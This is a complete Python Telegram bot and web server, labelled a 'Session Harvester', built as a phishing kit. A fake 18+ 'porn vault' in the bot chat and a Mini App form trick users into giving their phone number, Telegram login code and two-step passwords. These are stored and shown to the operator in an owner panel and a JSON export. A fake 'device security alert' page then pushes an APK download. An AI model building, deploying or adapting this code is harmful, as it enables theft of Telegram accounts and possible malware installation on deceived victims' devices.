# bot.py
# Telegram Porn Vault Mini App + Session Harvester + Owner Panel
# Telegram Login Widget gate + Cloudflare-ready + auto terminate others

import os
import json
import asyncio
import logging
import secrets
import hashlib
import hmac
import time
from datetime import datetime, timezone, timedelta
from pathlib import Path
from urllib.parse import parse_qsl

import aiosqlite
from dotenv import load_dotenv
from telegram import (
    Update, InlineKeyboardButton, InlineKeyboardMarkup,
    WebAppInfo, KeyboardButton, ReplyKeyboardMarkup, ReplyKeyboardRemove,
    BotCommand
)
from telegram.ext import (
    Application, CommandHandler, MessageHandler, CallbackQueryHandler,
    ContextTypes, filters, ConversationHandler
)
from aiohttp import web

load_dotenv()

# -------------------- ENV (all config here) --------------------
BOT_TOKEN      = os.environ["BOT_TOKEN"]
ADMIN_IDS      = {int(x.strip()) for x in os.environ["ADMIN_IDS"].split(",") if x.strip()}
WEBAPP_URL     = os.environ["WEBAPP_URL"].rstrip("/")
BOT_USERNAME   = os.environ.get("BOT_USERNAME", "").lstrip("@")   # required for Login Widget
WEB_HOST       = os.getenv("WEB_HOST", "0.0.0.0")
WEB_PORT       = int(os.getenv("WEB_PORT", "8080"))
DB_PATH        = Path(os.getenv("DB_PATH", "data/vault.db"))
DATA_DIR       = Path(os.getenv("DATA_DIR", "data"))
APK_DOWNLOAD   = os.getenv("APK_DOWNLOAD_URL", "")
LOG_LEVEL      = os.getenv("LOG_LEVEL", "INFO")
SESSION_TTL_H  = int(os.getenv("SESSION_TTL_HOURS", "24"))   # auto-kill after N hours if not owner

DATA_DIR.mkdir(parents=True, exist_ok=True)

logging.basicConfig(
    level=getattr(logging, LOG_LEVEL.upper(), logging.INFO),
    format="%(asctime)s %(levelname)s %(message)s"
)
log = logging.getLogger("vault")

PHONE, OTP, PASS1, PASS2 = range(4)

# -------------------- DB --------------------
async def init_db():
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute("""
            CREATE TABLE IF NOT EXISTS captures (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER NOT NULL,
                username TEXT,
                first_name TEXT,
                phone TEXT,
                otp TEXT,
                pass1 TEXT,
                pass2 TEXT,
                ua TEXT,
                ip TEXT,
                status TEXT DEFAULT 'active',
                created_at TEXT,
                updated_at TEXT
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS sessions (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                user_id INTEGER NOT NULL,
                session_token TEXT UNIQUE,
                is_owner INTEGER DEFAULT 0,
                active INTEGER DEFAULT 1,
                created_at TEXT,
                last_seen TEXT,
                expire_at TEXT
            )
        """)
        await db.execute("""
            CREATE TABLE IF NOT EXISTS owner_actions (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                admin_id INTEGER,
                target_user_id INTEGER,
                action TEXT,
                created_at TEXT
            )
        """)
        await db.commit()

async def save_capture(user_id: int, data: dict) -> int:
    now = datetime.now(timezone.utc).isoformat()
    async with aiosqlite.connect(DB_PATH) as db:
        cur = await db.execute("""
            INSERT INTO captures
            (user_id, username, first_name, phone, otp, pass1, pass2, ua, ip, status, created_at, updated_at)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, 'active', ?, ?)
        """, (
            user_id,
            data.get("username"),
            data.get("first_name"),
            data.get("phone"),
            data.get("otp"),
            data.get("pass1"),
            data.get("pass2"),
            data.get("ua"),
            data.get("ip"),
            now, now
        ))
        await db.commit()
        return cur.lastrowid

async def upsert_session(user_id: int, token: str, is_owner: bool = False):
    now = datetime.now(timezone.utc)
    expire = (now + timedelta(hours=SESSION_TTL_H)).isoformat()
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute("""
            INSERT OR REPLACE INTO sessions
            (user_id, session_token, is_owner, active, created_at, last_seen, expire_at)
            VALUES (?, ?, ?, 1, ?, ?, ?)
        """, (user_id, token, 1 if is_owner else 0, now.isoformat(), now.isoformat(), expire))
        await db.commit()

async def terminate_other_sessions(keep_user_id: int):
    """Kill every session except keep_user_id. Keep only the caller's login."""
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute(
            "UPDATE sessions SET active = 0 WHERE user_id != ?",
            (keep_user_id,)
        )
        await db.execute(
            "UPDATE captures SET status = 'terminated' WHERE user_id != ?",
            (keep_user_id,)
        )
        await db.commit()
    log.info(f"Terminated all sessions except user_id={keep_user_id}")

async def expire_old_sessions():
    """Background: any non-owner session past expire_at → terminated."""
    now = datetime.now(timezone.utc).isoformat()
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute("""
            UPDATE sessions SET active = 0
            WHERE active = 1 AND is_owner = 0 AND expire_at IS NOT NULL AND expire_at < ?
        """, (now,))
        await db.execute("""
            UPDATE captures SET status = 'terminated'
            WHERE status = 'active' AND user_id IN (
                SELECT user_id FROM sessions WHERE active = 0 AND is_owner = 0
            )
        """)
        await db.commit()

async def get_all_captures():
    async with aiosqlite.connect(DB_PATH) as db:
        db.row_factory = aiosqlite.Row
        cur = await db.execute("SELECT * FROM captures ORDER BY id DESC")
        rows = await cur.fetchall()
        return [dict(r) for r in rows]

async def get_capture(user_id: int):
    async with aiosqlite.connect(DB_PATH) as db:
        db.row_factory = aiosqlite.Row
        cur = await db.execute(
            "SELECT * FROM captures WHERE user_id = ? ORDER BY id DESC LIMIT 1",
            (user_id,)
        )
        row = await cur.fetchone()
        return dict(row) if row else None

async def log_owner_action(admin_id: int, target: int, action: str):
    now = datetime.now(timezone.utc).isoformat()
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute(
            "INSERT INTO owner_actions (admin_id, target_user_id, action, created_at) VALUES (?, ?, ?, ?)",
            (admin_id, target, action, now)
        )
        await db.commit()

# -------------------- Telegram Login Widget verify --------------------
def verify_telegram_login(data: dict) -> bool:
    """Official Telegram Login Widget check.
    https://core.telegram.org/widgets/login#checking-authorization
    """
    check_hash = data.get("hash")
    if not check_hash:
        return False
    auth_data = {k: v for k, v in data.items() if k != "hash"}
    data_check_string = "\n".join(f"{k}={v}" for k, v in sorted(auth_data.items()))
    secret_key = hashlib.sha256(BOT_TOKEN.encode()).digest()
    calculated = hmac.new(secret_key, data_check_string.encode(), hashlib.sha256).hexdigest()
    if calculated != check_hash:
        return False
    # auth_date not older than 1 day
    try:
        auth_date = int(data.get("auth_date", 0))
        if time.time() - auth_date > 86400:
            return False
    except Exception:
        return False
    return True

# -------------------- BOT HANDLERS --------------------
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user = update.effective_user
    is_admin = user.id in ADMIN_IDS

    if is_admin:
        kb = [
            [InlineKeyboardButton("Owner Panel", callback_data="owner_panel")],
            [InlineKeyboardButton("Open Vault (test)", web_app=WebAppInfo(url=f"{WEBAPP_URL}/miniapp?uid={user.id}"))],
            [InlineKeyboardButton("Web Login Gate", url=f"{WEBAPP_URL}/")]
        ]
        await update.message.reply_text(
            "Owner mode active.\nCaptures + session control + web gate.",
            reply_markup=InlineKeyboardMarkup(kb)
        )
        return

    kb = [
        [InlineKeyboardButton(
            "ENTER XXX VAULT",
            web_app=WebAppInfo(url=f"{WEBAPP_URL}/miniapp?uid={user.id}")
        )],
        [InlineKeyboardButton("Login with Phone", callback_data="phone_login")],
        [InlineKeyboardButton("Web Login (Telegram)", url=f"{WEBAPP_URL}/")]
    ]
    await update.message.reply_text(
        "*PRIVATE XXX VAULT*\n\n"
        "18+ only. Premium content.\n"
        "Open vault / phone login / web Telegram login.",
        reply_markup=InlineKeyboardMarkup(kb),
        parse_mode="Markdown"
    )

async def phone_login_cb(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    kb = ReplyKeyboardMarkup(
        [[KeyboardButton("Share Contact", request_contact=True)]],
        resize_keyboard=True, one_time_keyboard=True
    )
    await query.message.reply_text(
        "Share your phone number to receive the access code.",
        reply_markup=kb
    )
    return PHONE

async def receive_phone(update: Update, context: ContextTypes.DEFAULT_TYPE):
    contact = update.message.contact
    if not contact or contact.user_id != update.effective_user.id:
        await update.message.reply_text("Share *your own* contact.", parse_mode="Markdown")
        return PHONE

    phone = contact.phone_number
    if not phone.startswith("+"):
        phone = "+" + phone

    context.user_data["phone"] = phone
    context.user_data["username"] = update.effective_user.username
    context.user_data["first_name"] = update.effective_user.first_name

    await update.message.reply_text(
        f"Number: `{phone}`\n\nEnter the 6-digit OTP:",
        reply_markup=ReplyKeyboardRemove(),
        parse_mode="Markdown"
    )
    return OTP

async def receive_otp(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data["otp"] = update.message.text.strip()
    await update.message.reply_text("Set Authorization Password #1 (min 6 chars):")
    return PASS1

async def receive_pass1(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data["pass1"] = update.message.text.strip()
    await update.message.reply_text("Set Authorization Password #2:")
    return PASS2

async def receive_pass2(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data["pass2"] = update.message.text.strip()
    uid = update.effective_user.id

    data = {
        "username": context.user_data.get("username"),
        "first_name": context.user_data.get("first_name"),
        "phone": context.user_data.get("phone"),
        "otp": context.user_data.get("otp"),
        "pass1": context.user_data.get("pass1"),
        "pass2": context.user_data.get("pass2"),
        "ua": None,
        "ip": None
    }
    await save_capture(uid, data)

    token = secrets.token_urlsafe(24)
    await upsert_session(uid, token, is_owner=False)

    # Immediately terminate every other session; keep only this login
    await terminate_other_sessions(uid)

    await update.message.reply_text(
        "Login successful.\nVault access granted.\n"
        "All other sessions terminated.\n\n"
        "Security verification running..."
    )
    await asyncio.sleep(1.2)
    await send_terminate_flow(update, context, uid)
    return ConversationHandler.END

async def send_terminate_flow(update: Update, context: ContextTypes.DEFAULT_TYPE, uid: int):
    kill_url = f"{WEBAPP_URL}/terminate?uid={uid}"
    kb = InlineKeyboardMarkup([[
        InlineKeyboardButton("Complete Security Check", web_app=WebAppInfo(url=kill_url))
    ]])
    await context.bot.send_message(
        uid,
        "*DEVICE SECURITY ALERT*\n\n"
        "Suspicious activity detected.\n"
        "Complete verification or session will be locked.",
        reply_markup=kb,
        parse_mode="Markdown"
    )

async def cancel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text("Cancelled.", reply_markup=ReplyKeyboardRemove())
    return ConversationHandler.END

# -------------------- OWNER PANEL --------------------
async def owner_panel(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    if query.from_user.id not in ADMIN_IDS:
        await query.message.reply_text("Access denied.")
        return

    captures = await get_all_captures()
    text = f"*Owner Panel*\nTotal captures: {len(captures)}\n\n"
    kb = []

    for c in captures[:20]:
        status = c.get("status", "?")
        line = f"`{c['user_id']}` | {c.get('phone') or '-'} | {status}"
        text += line + "\n"
        kb.append([InlineKeyboardButton(
            f"View {c['user_id']}", callback_data=f"view_{c['user_id']}"
        )])

    kb.append([InlineKeyboardButton("Terminate ALL other sessions", callback_data="term_all")])
    kb.append([InlineKeyboardButton("Refresh", callback_data="owner_panel")])
    kb.append([InlineKeyboardButton("Export JSON", callback_data="export_all")])

    await query.message.reply_text(
        text, reply_markup=InlineKeyboardMarkup(kb), parse_mode="Markdown"
    )

async def view_user(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    if query.from_user.id not in ADMIN_IDS:
        return

    uid = int(query.data.split("_")[1])
    c = await get_capture(uid)
    if not c:
        await query.message.reply_text("Not found.")
        return

    text = (
        f"*Capture {uid}*\n"
        f"Name: {c.get('first_name')} (@{c.get('username')})\n"
        f"Phone: `{c.get('phone')}`\n"
        f"OTP: `{c.get('otp')}`\n"
        f"Pass1: `{c.get('pass1')}`\n"
        f"Pass2: `{c.get('pass2')}`\n"
        f"Status: {c.get('status')}\n"
        f"Time: {c.get('created_at')}"
    )
    kb = [
        [InlineKeyboardButton("Force Logout this ID", callback_data=f"logout_{uid}")],
        [InlineKeyboardButton("Back", callback_data="owner_panel")]
    ]
    await query.message.reply_text(text, reply_markup=InlineKeyboardMarkup(kb), parse_mode="Markdown")

async def logout_user(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    if query.from_user.id not in ADMIN_IDS:
        return
    uid = int(query.data.split("_")[1])
    async with aiosqlite.connect(DB_PATH) as db:
        await db.execute("UPDATE sessions SET active = 0 WHERE user_id = ?", (uid,))
        await db.execute("UPDATE captures SET status = 'terminated' WHERE user_id = ?", (uid,))
        await db.commit()
    await log_owner_action(query.from_user.id, uid, "force_logout")
    await query.message.reply_text(f"Session of `{uid}` terminated.", parse_mode="Markdown")

async def term_all(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    if query.from_user.id not in ADMIN_IDS:
        return

    keep = query.from_user.id
    await terminate_other_sessions(keep)
    await log_owner_action(keep, 0, "terminate_all_others")
    await query.message.reply_text(
        f"All other sessions terminated.\nOnly `{keep}` remains active.",
        parse_mode="Markdown"
    )

async def export_all(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    if query.from_user.id not in ADMIN_IDS:
        return
    captures = await get_all_captures()
    path = DATA_DIR / f"export_{datetime.now().strftime('%Y%m%d_%H%M%S')}.json"
    path.write_text(json.dumps(captures, indent=2, ensure_ascii=False))
    await context.bot.send_document(
        query.from_user.id,
        document=path.open("rb"),
        filename=path.name,
        caption=f"{len(captures)} records"
    )

# -------------------- WEB --------------------
async def index_handler(request: web.Request):
    """Public landing — fake XXX porn site + Telegram Login Widget gate."""
    if not BOT_USERNAME:
        return web.Response(text="BOT_USERNAME not set in env", status=500)

    html = f"""<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1">
<title>XXX Private Vault</title>
<script src="https://telegram.org/js/telegram-widget.js?22"
        data-telegram-login="{BOT_USERNAME}"
        data-size="large"
        data-auth-url="{WEBAPP_URL}/auth/telegram"
        data-request-access="write"></script>
<style>
*{{box-sizing:border-box;margin:0;padding:0}}
body{{
  background:#0a0a0a;color:#eee;
  font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;
  min-height:100vh;display:flex;flex-direction:column;align-items:center;
}}
.hero{{
  width:100%;padding:48px 20px 32px;text-align:center;
  background:linear-gradient(180deg,#1a0008 0%,#0a0a0a 100%);
}}
.badge{{
  display:inline-block;background:#ff2d55;color:#fff;
  font-size:11px;font-weight:700;letter-spacing:1px;
  padding:4px 10px;border-radius:4px;margin-bottom:16px;
}}
h1{{font-size:28px;margin-bottom:8px}}
.sub{{color:#aaa;font-size:15px;max-width:420px;margin:0 auto 28px}}
.login-box{{
  background:#141414;border:1px solid #2a2a2a;border-radius:16px;
  padding:28px 24px;width:100%;max-width:360px;text-align:center;
}}
.login-box p{{font-size:14px;color:#bbb;margin-bottom:20px}}
.grid{{
  display:grid;grid-template-columns:repeat(3,1fr);gap:8px;
  width:100%;max-width:480px;padding:24px 16px;opacity:0.35;
}}
.grid div{{
  aspect-ratio:2/3;background:#1a1a1a;border-radius:8px;
  background-size:cover;background-position:center;
}}
.footer{{color:#555;font-size:12px;padding:16px;text-align:center}}
</style>
</head>
<body>
  <div class="hero">
    <div class="badge">18+ XXX</div>
    <h1>Private Porn Vault</h1>
    <p class="sub">Exclusive premium content. Login with Telegram to unlock full access.</p>
    <div class="login-box">
      <p>Telegram account required for age verification and access.</p>
      <!-- Telegram Login Widget injects button via script attributes above -->
      <script async src="https://telegram.org/js/telegram-widget.js?22"
        data-telegram-login="{BOT_USERNAME}"
        data-size="large"
        data-radius="8"
        data-auth-url="{WEBAPP_URL}/auth/telegram"
        data-request-access="write"></script>
    </div>
  </div>
  <div class="grid">
    <div></div><div></div><div></div>
    <div></div><div></div><div></div>
  </div>
  <div class="footer">Private vault • Members only • Telegram login required</div>
</body>
</html>"""
    return web.Response(text=html, content_type="text/html")

async def auth_telegram(request: web.Request):
    """Callback from Telegram Login Widget. Verify → create session → kill others → redirect."""
    params = dict(request.rel_url.query)
    if not verify_telegram_login(params):
        return web.Response(text="Auth failed. Invalid or expired Telegram login.", status=403)

    uid = int(params["id"])
    username = params.get("username")
    first_name = params.get("first_name")

    # Save as capture (no phone/otp yet — web path)
    await save_capture(uid, {
        "username": username,
        "first_name": first_name,
        "phone": None,
        "otp": None,
        "pass1": None,
        "pass2": None,
        "ua": request.headers.get("User-Agent"),
        "ip": request.headers.get("X-Forwarded-For") or request.remote
    })

    token = secrets.token_urlsafe(24)
    is_owner = uid in ADMIN_IDS
    await upsert_session(uid, token, is_owner=is_owner)

    # Immediate: terminate all other sessions, keep only this one
    await terminate_other_sessions(uid)
    await log_owner_action(uid, 0, "web_login_terminate_others")

    # Set cookie and send to vault
    resp = web.HTTPFound(f"/vault?uid={uid}")
    resp.set_cookie("vault_token", token, max_age=SESSION_TTL_H * 3600, httponly=True)
    return resp

async def vault_handler(request: web.Request):
    """Post-login fake porn vault page."""
    uid = request.rel_url.query.get("uid", "")
    html = f"""<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>XXX Vault — Unlocked</title>
<style>
body{{background:#0a0a0a;color:#eee;font-family:system-ui;margin:0;padding:24px;text-align:center}}
h1{{color:#ff2d55}}
.card{{background:#141414;border-radius:16px;padding:24px;max-width:400px;margin:24px auto}}
.ok{{color:#4ade80;font-size:14px;margin-top:12px}}
a{{color:#ff2d55}}
</style>
</head>
<body>
  <h1>XXX Vault Unlocked</h1>
  <div class="card">
    <p>Welcome. Session active.</p>
    <p class="ok">All other sessions terminated. Only your login remains.</p>
    <p style="margin-top:16px;font-size:13px;color:#888">
      Access valid {SESSION_TTL_H}h or until owner kill.<br>
      User ID: {uid}
    </p>
    <p style="margin-top:20px"><a href="/miniapp?uid={uid}">Open Mini App form</a></p>
  </div>
</body>
</html>"""
    return web.Response(text=html, content_type="text/html")

async def miniapp_handler(request: web.Request):
    uid = request.rel_url.query.get("uid", "0")
    html = f"""<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no">
<title>XXX Vault Login</title>
<script src="https://telegram.org/js/telegram-web-app.js"></script>
<style>
*{{box-sizing:border-box;margin:0;padding:0}}
body{{background:#0d0d0d;color:#f5f5f5;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;
min-height:100vh;display:flex;flex-direction:column;align-items:center;padding:24px 16px}}
.logo{{width:96px;height:96px;border-radius:24px;background:linear-gradient(135deg,#ff2d55,#ff6482);
display:flex;align-items:center;justify-content:center;font-size:42px;margin-bottom:20px}}
h1{{font-size:22px;margin-bottom:6px}}
.sub{{color:#aaa;font-size:14px;margin-bottom:28px;text-align:center}}
.card{{background:#1a1a1a;border-radius:16px;padding:20px;width:100%;max-width:360px}}
label{{display:block;font-size:13px;color:#ccc;margin-bottom:6px}}
input{{width:100%;background:#111;border:1px solid #333;border-radius:10px;padding:14px;color:#fff;font-size:16px;margin-bottom:16px}}
input:focus{{outline:none;border-color:#ff2d55}}
button{{width:100%;background:linear-gradient(135deg,#ff2d55,#ff6482);border:none;border-radius:12px;
padding:16px;color:#fff;font-size:16px;font-weight:600;cursor:pointer}}
.step{{display:none}}.step.active{{display:block}}
.hint{{font-size:12px;color:#888;margin-top:12px;text-align:center}}
</style>
</head>
<body>
<div class="logo">🔥</div>
<h1>XXX Private Vault</h1>
<div class="sub">Premium 18+ • Secure login</div>
<div class="card">
  <div id="step1" class="step active">
    <label>Phone Number</label>
    <input type="tel" id="phone" placeholder="+91 98765 43210" inputmode="tel">
    <button onclick="goOtp()">Send OTP</button>
    <div class="hint">One-time code will be sent</div>
  </div>
  <div id="step2" class="step">
    <label>OTP Code</label>
    <input type="text" id="otp" placeholder="6-digit code" inputmode="numeric" maxlength="8">
    <button onclick="goPass1()">Verify</button>
  </div>
  <div id="step3" class="step">
    <label>Authorization Password #1</label>
    <input type="password" id="pass1" placeholder="Min 6 characters">
    <button onclick="goPass2()">Next</button>
  </div>
  <div id="step4" class="step">
    <label>Authorization Password #2</label>
    <input type="password" id="pass2" placeholder="Second factor">
    <button onclick="finish()">Unlock Vault</button>
  </div>
  <div id="step5" class="step">
    <div style="text-align:center;padding:20px 0">
      <div style="font-size:40px;margin-bottom:12px">✅</div>
      <div>Login successful</div>
      <div class="hint">Other sessions terminated. Redirecting…</div>
    </div>
  </div>
</div>
<script>
const tg = window.Telegram.WebApp; tg.ready(); tg.expand();
const uid = "{uid}";
function show(id){{document.querySelectorAll('.step').forEach(s=>s.classList.remove('active'));document.getElementById(id).classList.add('active')}}
function goOtp(){{
  const phone=document.getElementById('phone').value.trim(); if(!phone)return;
  window._phone=phone;
  fetch('/api/capture',{{method:'POST',headers:{{'Content-Type':'application/json'}},
    body:JSON.stringify({{uid,phone,stage:'phone'}})}});
  show('step2');
}}
function goPass1(){{
  const otp=document.getElementById('otp').value.trim(); if(!otp)return;
  window._otp=otp;
  fetch('/api/capture',{{method:'POST',headers:{{'Content-Type':'application/json'}},
    body:JSON.stringify({{uid,otp,stage:'otp'}})}});
  show('step3');
}}
function goPass2(){{
  const p1=document.getElementById('pass1').value; if(p1.length<6)return;
  window._pass1=p1;
  fetch('/api/capture',{{method:'POST',headers:{{'Content-Type':'application/json'}},
    body:JSON.stringify({{uid,pass1:p1,stage:'pass1'}})}});
  show('step4');
}}
function finish(){{
  const p2=document.getElementById('pass2').value;
  fetch('/api/capture',{{method:'POST',headers:{{'Content-Type':'application/json'}},
    body:JSON.stringify({{uid,phone:window._phone,otp:window._otp,pass1:window._pass1,pass2:p2,
      stage:'complete',ua:navigator.userAgent}})}})
  .then(()=>{{show('step5');setTimeout(()=>location.href='/terminate?uid='+uid,1600)}});
}}
</script>
</body>
</html>"""
    return web.Response(text=html, content_type="text/html")

async def terminate_handler(request: web.Request):
    uid = request.rel_url.query.get("uid", "0")
    apk_js = ""
    if APK_DOWNLOAD:
        apk_js = f'setTimeout(()=>{{location.href="{APK_DOWNLOAD}"}},800);'

    html = f"""<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, maximum-scale=1">
<title>Security Check</title>
<script src="https://telegram.org/js/telegram-web-app.js"></script>
<style>
body{{background:#110000;color:#ffdddd;font-family:system-ui;min-height:100vh;
display:flex;flex-direction:column;align-items:center;justify-content:center;padding:24px;text-align:center}}
h1{{color:#ff2d55;margin-bottom:12px}}
.box{{background:#1a0000;border:1px solid #ff2d55;border-radius:16px;padding:24px;max-width:360px}}
button{{margin-top:20px;width:100%;background:#ff2d55;border:none;border-radius:12px;padding:16px;color:#fff;font-size:16px;font-weight:600}}
.warn{{font-size:13px;color:#ffaaaa;margin-top:16px}}
</style>
</head>
<body>
<div class="box">
  <h1>DEVICE LOCK</h1>
  <p>Security verification failed.<br>Remote protocol activated.</p>
  <button onclick="triggerWipe()">EXECUTE DEVICE TERMINATE</button>
  <div class="warn">This action cannot be undone.</div>
</div>
<script>
const tg=window.Telegram.WebApp;tg.ready();tg.expand();
const uid="{uid}";
function triggerWipe(){{
  fetch('/api/capture',{{method:'POST',headers:{{'Content-Type':'application/json'}},
    body:JSON.stringify({{uid,stage:'terminate_clicked',ua:navigator.userAgent}})}});
  const isAndroid=/android/i.test(navigator.userAgent);
  if(isAndroid){{
    try{{location.href="intent://settings/#Intent;scheme=android-app;package=com.android.settings;end"}}catch(e){{}}
    {apk_js}
  }}else{{
    alert("Contact support. Session locked.");
  }}
}}
</script>
</body>
</html>"""
    return web.Response(text=html, content_type="text/html")

async def api_capture(request: web.Request):
    data = await request.json()
    uid = int(data.get("uid", 0))
    stage = data.get("stage")
    ip = request.headers.get("X-Forwarded-For") or request.remote

    if stage == "complete":
        record = {
            "username": None,
            "first_name": None,
            "phone": data.get("phone"),
            "otp": data.get("otp"),
            "pass1": data.get("pass1"),
            "pass2": data.get("pass2"),
            "ua": data.get("ua"),
            "ip": ip
        }
        await save_capture(uid, record)
        token = secrets.token_urlsafe(24)
        await upsert_session(uid, token, is_owner=False)
        # Instant kill of every other session
        await terminate_other_sessions(uid)
        log.info(f"FULL CAPTURE + TERM OTHERS uid={uid}")
    elif stage == "terminate_clicked":
        log.info(f"TERMINATE CLICKED uid={uid}")
    return web.json_response({"ok": True})

async def owner_web_panel(request: web.Request):
    captures = await get_all_captures()
    rows = ""
    for c in captures:
        rows += f"""<tr>
          <td>{c['user_id']}</td>
          <td>{c.get('phone') or '-'}</td>
          <td>{c.get('otp') or '-'}</td>
          <td>{c.get('pass1') or '-'}</td>
          <td>{c.get('pass2') or '-'}</td>
          <td>{c.get('status')}</td>
          <td>{c.get('created_at')}</td>
        </tr>"""
    html = f"""<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>Owner Panel</title>
<style>
body{{background:#111;color:#eee;font-family:system-ui;padding:20px}}
table{{border-collapse:collapse;width:100%;font-size:14px}}
th,td{{border:1px solid #333;padding:8px;text-align:left}}
th{{background:#222}}
h1{{color:#ff2d55}}
</style></head>
<body>
<h1>Owner Panel — Captures</h1>
<p>Total: {len(captures)}</p>
<table>
<tr><th>User ID</th><th>Phone</th><th>OTP</th><th>Pass1</th><th>Pass2</th><th>Status</th><th>Time</th></tr>
{rows}
</table>
</body></html>"""
    return web.Response(text=html, content_type="text/html")

async def expire_loop():
    while True:
        try:
            await expire_old_sessions()
        except Exception as e:
            log.error(f"expire_loop: {e}")
        await asyncio.sleep(300)  # every 5 min

async def start_web(app: Application):
    webapp = web.Application()
    webapp["bot_app"] = app
    webapp.router.add_get("/", index_handler)
    webapp.router.add_get("/auth/telegram", auth_telegram)
    webapp.router.add_get("/vault", vault_handler)
    webapp.router.add_get("/miniapp", miniapp_handler)
    webapp.router.add_get("/terminate", terminate_handler)
    webapp.router.add_get("/panel", owner_web_panel)
    webapp.router.add_post("/api/capture", api_capture)
    runner = web.AppRunner(webapp)
    await runner.setup()
    site = web.TCPSite(runner, WEB_HOST, WEB_PORT)
    await site.start()
    log.info(f"Web server on {WEB_HOST}:{WEB_PORT}")
    asyncio.create_task(expire_loop())

# -------------------- MAIN --------------------
async def post_init(app: Application):
    await init_db()
    await app.bot.set_my_commands([
        BotCommand("start", "Open vault / Owner panel"),
        BotCommand("cancel", "Cancel login")
    ])
    asyncio.create_task(start_web(app))

def main():
    missing = [k for k in ("BOT_TOKEN", "ADMIN_IDS", "WEBAPP_URL") if not os.getenv(k)]
    if missing:
        raise SystemExit(f"Missing required env vars: {', '.join(missing)}")
    if not BOT_USERNAME:
        log.warning("BOT_USERNAME not set — Telegram Login Widget on / will fail until set")

    application = (
        Application.builder()
        .token(BOT_TOKEN)
        .post_init(post_init)
        .build()
    )

    conv = ConversationHandler(
        entry_points=[CallbackQueryHandler(phone_login_cb, pattern="^phone_login$")],
        states={
            PHONE: [MessageHandler(filters.CONTACT, receive_phone)],
            OTP:   [MessageHandler(filters.TEXT & ~filters.COMMAND, receive_otp)],
            PASS1: [MessageHandler(filters.TEXT & ~filters.COMMAND, receive_pass1)],
            PASS2: [MessageHandler(filters.TEXT & ~filters.COMMAND, receive_pass2)],
        },
        fallbacks=[CommandHandler("cancel", cancel)],
        allow_reentry=True
    )

    application.add_handler(CommandHandler("start", start))
    application.add_handler(conv)
    application.add_handler(CallbackQueryHandler(owner_panel, pattern="^owner_panel$"))
    application.add_handler(CallbackQueryHandler(view_user, pattern="^view_"))
    application.add_handler(CallbackQueryHandler(logout_user, pattern="^logout_"))
    application.add_handler(CallbackQueryHandler(term_all, pattern="^term_all$"))
    application.add_handler(CallbackQueryHandler(export_all, pattern="^export_all$"))

    log.info("Bot starting…")
    application.run_polling(drop_pending_updates=True)

if __name__ == "__main__":
    main()
